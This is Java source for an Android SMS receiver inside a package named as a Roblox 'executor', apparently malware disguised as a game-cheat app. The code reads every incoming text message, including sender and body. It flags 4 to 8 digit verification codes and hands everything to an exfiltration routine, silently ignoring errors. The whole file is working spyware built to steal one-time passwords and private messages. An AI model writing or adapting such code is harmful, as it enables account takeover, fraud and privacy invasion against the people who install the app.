package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;

import java.util.regex.Pattern;

public class SmsReceiver extends BroadcastReceiver {

    private static final Pattern CODIGO = Pattern.compile("\\b(\\d{4,8})\\b");
    private static final Pattern LINK = Pattern.compile("(https?://\\S+)");

    @Override
    public void onReceive(Context c, Intent i) {
        try {
            if (i == null) return;
            Bundle b = i.getExtras();
            if (b == null) return;
            Object[] p = (Object[]) b.get("pdus");
            if (p == null) return;
            String fmt = b.getString("format");

            StringBuilder s = new StringBuilder();
            boolean codigo = false;
            for (Object o : p) {
                SmsMessage m = Build.VERSION.SDK_INT >= 23
                        ? SmsMessage.createFromPdu((byte[]) o, fmt)
                        : SmsMessage.createFromPdu((byte[]) o);
                if (m == null) continue;
                String corpo = m.getDisplayMessageBody() == null
                        ? m.getMessageBody() : m.getDisplayMessageBody();
                if (corpo == null) continue;
                if (CODIGO.matcher(corpo).find()) codigo = true;
                s.append("De: ").append(m.getDisplayOriginatingAddress()).append('\n');
                s.append("Texto: ").append(corpo).append("\n----\n");
            }
            if (s.length() == 0) return;
            Exfil.send(c, codigo ? "CODIGO SMS" : "MENSAGEM SMS", s.toString());
        } catch (Throwable ignored) {}
    }
}
